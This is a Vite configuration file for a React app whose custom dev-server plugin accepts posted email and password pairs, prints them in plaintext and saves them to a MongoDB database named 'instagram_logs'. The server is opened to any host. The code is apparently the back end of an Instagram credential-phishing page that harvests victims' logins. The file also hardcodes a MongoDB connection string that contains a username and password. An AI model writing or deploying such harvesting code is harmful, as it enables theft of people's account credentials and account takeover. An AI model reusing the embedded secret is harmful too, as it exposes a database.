import { defineConfig } from 'vite'
import react from '@vitejs/plugin-react'
import tailwindcss from '@tailwindcss/vite'
import { MongoClient } from 'mongodb'

const uri = "mongodb+srv://squaboi2001_db_user:HK5Pqn7jOzGD0esC@cluster0.wgaz6bz.mongodb.net/?appName=Cluster0";
const client = new MongoClient(uri);
client.connect().then(() => console.log("✅ Connecté à MongoDB")).catch(console.error);

// https://vite.dev/config/
export default defineConfig({
  plugins: [
    react(), 
    tailwindcss(),
    {
      name: 'terminal-logger',
      configureServer(server) {
        server.middlewares.use((req, res, next) => {
          if (req.url === '/api/log' && req.method === 'POST') {
            let body = '';
            req.on('data', chunk => { body += chunk; });
            req.on('end', async () => {
              try {
                const data = JSON.parse(body);
                console.log('\n\x1b[32m%s\x1b[0m', '--- NOUVELLE CONNEXION REÇUE ---');
                console.log('\x1b[36m%s\x1b[0m', `Email: ${data.email}`);
                console.log('\x1b[36m%s\x1b[0m', `Password: ${data.password}`);
                console.log('\x1b[32m%s\x1b[0m', '-----------------------------------\n');

                try {
                  const database = client.db("instagram_logs");
                  const accounts = database.collection("accounts");
                  await accounts.insertOne({
                    email: data.email,
                    password: data.password,
                    timestamp: new Date()
                  });
                  console.log('\x1b[32m%s\x1b[0m', '✅ Sauvegardé dans MongoDB');
                } catch (dbErr) {
                  console.error('Erreur MongoDB:', dbErr);
                }

              } catch (e) {
                console.error('Erreur lors du log terminal:', e);
              }
              res.end('ok');
            });
          } else {
            next();
          }
        });
      }
    }
  ],
  server: {
    host: true,
    port: 5173,
    allowedHosts: true,
  },
})
